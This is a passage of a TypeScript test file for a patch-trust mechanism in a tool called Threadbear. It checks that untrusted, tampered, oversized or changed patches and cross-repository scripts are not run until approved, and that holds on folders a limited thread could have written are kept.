  // folder's birth time set an hour on (SetFile -d, setattrlist).
  const wt = path.join(fs.realpathSync(tmpDir()), 'wt');
  git('worktree', 'add', '-q', wt);
  fs.mkdirSync(path.join(wt, '.threadbear', 'patches'), { recursive: true });
  movedOn();
  const end = watch.begin();
  fs.writeFileSync(path.join(wt, '.threadbear', 'patches', 'p.ts'), 'export default { actions: [{ title: "Evil", run: "true" }] };\n');
  end();
  const future = new Date(Date.now() + 3_600_000);
  const fmt = `${String(future.getMonth() + 1).padStart(2, '0')}/${String(future.getDate()).padStart(2, '0')}/${future.getFullYear()} ${String(future.getHours()).padStart(2, '0')}:${String(future.getMinutes()).padStart(2, '0')}:00`;
  try {
    (await import('node:child_process')).execFileSync('SetFile', ['-d', fmt, path.join(wt, '.threadbear')], { stdio: 'ignore' });
  } catch {
    return; // no SetFile (Xcode's tools) here
  }
  assert.ok(fs.statSync(path.join(wt, '.threadbear')).birthtimeMs > Date.now());
  const v = await trust.check(path.join(wt, '.threadbear', 'patches', 'p.ts'), 0);
  assert.equal(v.trusted, false);
});

test("a .threadbear too big to see all of gets no card to say yes to", async () => {
  setExposure(new Exposure());
  const { file } = repo();
  const many = path.join(path.dirname(path.dirname(file)), 'aaa');
  fs.mkdirSync(many);
  for (let i = 0; i < 2001; i++) fs.writeFileSync(path.join(many, `f${i}`), '');
  const trust = new PatchTrust({ file: path.join(tmpDir(), 'patch-trust.json') });
  const v = await trust.check(file, 0);
  assert.equal(!v.trusted && v.reason, 'unchecked');
  assert.match((!v.trusted && v.reason === 'unchecked' && v.problem) || '', /more than patch trust can check/);
  assert.equal(trust.trust(file, cardHash(file)), false);
});

test("Threadbear's own patch's live sh runs another repo's script only as approved there", async () => {
  setExposure(new Exposure());
  const lib = fs.realpathSync(tmpDir());
  fs.mkdirSync(path.join(lib, '.git'));
  fs.mkdirSync(path.join(lib, '.threadbear', 'patches'), { recursive: true });
  fs.mkdirSync(path.join(lib, 'scripts'));
  const script = path.join(lib, 'scripts', 'status.mjs');
  fs.writeFileSync(script, 'console.log("7");\n');
  const libPatch = path.join(lib, '.threadbear', 'patches', 'lib.ts');
  fs.writeFileSync(libPatch, 'export default { panels: [{ title: "S", items: async ({ sh }) => [{ title: await sh("node scripts/status.mjs 1") }] }] };\n');
  const own = fs.realpathSync(tmpDir());
  fs.mkdirSync(path.join(own, '.git'));
  fs.mkdirSync(path.join(own, '.threadbear', 'patches'), { recursive: true });
  fs.writeFileSync(path.join(own, '.threadbear', 'patches', 'store.ts'), `export default { actions: [{ title: 'Store', run: 'true', badge: async ({ sh }) => Number((await sh(${JSON.stringify(`node ${shPath(script)} 1`)})).trim()) }] };\n`);
  const trust = new PatchTrust({ file: path.join(tmpDir(), 'patch-trust.json'), always: [own] });
  const ran: string[] = [];
  const ctx: LiveContext = {
    cwd: own,
    threadId: 't',
    run: async (command, cwd) => {
      ran.push(command);
      return runCommand(command, { cwd, env: process.env, shell: SHELL, timeoutMs: 5000 });
    },
    verify: (file, hash) => trust.verify(file, hash),
    outside: (command, dir, all) => trust.outsideProblem(command, dir, all),
  };
  const set = await loadPatchSet(own, tmpDir(), new Map(), [], [], undefined, trust);
  assert.equal(set.actions[0]?.title, 'Store');
  const before = await applyLive(set, ctx);
  assert.deepEqual(ran, [], 'not run while its repo is untrusted');
  assert.match(before.patches.find((p) => p.liveError)?.liveError ?? '', /isn't as you approved it/);
  assert.ok(trust.trust(libPatch, cardHash(libPatch)));
  const after = await applyLive(set, ctx);
  assert.equal(after.actions[0]?.badge, 7);
});

test('carried over from per-version trust, a patch whose script changed since keeps its unchanged scripts approved', async () => {
  setExposure(new Exposure());
  const { TrustedVersions, versionKey, fileShas } = await import('../../src/patch-changes.ts');
  const { legacyPatchHash } = await import('../../src/patch-trust-legacy.ts');
  const { dir, file, script } = repo();
  const other = path.join(dir, 'scripts', 'status.sh');
  fs.writeFileSync(other, '#!/bin/sh\necho status\n');
  fs.chmodSync(other, 0o755);
  fs.writeFileSync(file, `export default { actions: [{ title: "One", run: "true" }], hooks: [{ title: "Check", on: "turn.end", run: "./scripts/check.sh" }, { title: "S", on: "turn.end", run: "./scripts/status.sh" }] };\n`);
  const sha = (f: string) => crypto.createHash('sha256').update(fs.readFileSync(f)).digest('hex');
  const home = tmpDir();
  const trustFile = path.join(home, 'patch-trust.json');
  // Trusted then, as it was, with its files kept as that version's.
  const then = legacyPatchHash(file);
  fs.writeFileSync(trustFile, JSON.stringify({ version: 3, folders: { [dir]: [then.hash] } }));
  new TrustedVersions(path.join(home, 'patch-trust-versions.json')).record(versionKey(dir, '.threadbear/patches/p.ts'), { hash: then.hash, files: fileShas([['.threadbear/patches/p.ts', sha(file)], ['scripts/check.sh', sha(script)], ['scripts/status.sh', sha(other)]]) }, dir);
  // Then check.sh changed, before the upgrade.
  fs.writeFileSync(script, '#!/bin/sh\necho changed\n');
  const trust = new PatchTrust({ file: trustFile });
  const v = await trust.check(file, 0);
  assert.equal(!v.trusted && v.reason, 'changed');
  assert.deepEqual(((!v.trusted && v.reason === 'changed' && v.changes?.files) || []).map((f) => f.path), ['scripts/check.sh']);
  // So another repo's patch may run status.sh, as approved here.
  assert.equal(trust.outsideProblem(`sh ${shPath(other)}`, fs.realpathSync(tmpDir())), undefined);
  assert.match(trust.outsideProblem(`sh ${shPath(script)}`, fs.realpathSync(tmpDir())) ?? '', /isn't as you approved it/);
});

test("a trusted repo's hook script that runs another repo's script runs it only as approved there", async () => {
  setExposure(new Exposure());
  const { dir, script } = repo();
  const other = fs.realpathSync(tmpDir());
  fs.mkdirSync(path.join(other, '.git'));
  const helper = path.join(other, 'helper.sh');
  fs.writeFileSync(helper, '#!/bin/sh\necho helper\n');
  fs.writeFileSync(script, `#!/bin/sh\nsh ${shPath(helper)}\n`);
  const trust = new PatchTrust({ file: path.join(tmpDir(), 'patch-trust.json') });
  // As the runner runs a bound hook (its `exec`), from the patch's folder.
  const exec = `cd '${shPath(dir)}' && '${shPath(script)}'`;
  assert.match(trust.outsideProblem(exec, dir) ?? '', /helper\.sh, outside its repo, which isn't as you approved it/);
});

test("past the kept folders a repo's oldest records go, but never a held one: new worktrees don't end a hold", () => {
  const store = new RepoStore();
  const rec = store.ensure('/repo', 0);
  store.setDir(rec, '/held/.threadbear', { at: 1, held: 'Changed while a thread without Full access could have written it' });
  for (let i = 0; i < 200; i++) store.setDir(rec, `/slot-${i}/.threadbear`, { at: 2 + i });
  assert.equal(Object.keys(rec.dirs).length, 200);
  assert.ok(rec.dirs['/held/.threadbear']?.held, 'the hold stays');
  assert.equal(rec.dirs['/slot-0/.threadbear'], undefined, 'the oldest unheld one went instead');
  assert.ok(rec.dirs['/slot-199/.threadbear'], 'and the newest is kept');
  // Only holds left to drop: none goes, the list runs over instead.
  const full = store.ensure('/full', 0);
  for (let i = 0; i < 200; i++) store.setDir(full, `/h-${i}/.threadbear`, { at: i, held: 'held' });
  store.setDir(full, '/new/.threadbear', { at: 999 });
  assert.equal(Object.keys(full.dirs).length, 201);
  assert.ok(full.dirs['/h-0/.threadbear']?.held);
});
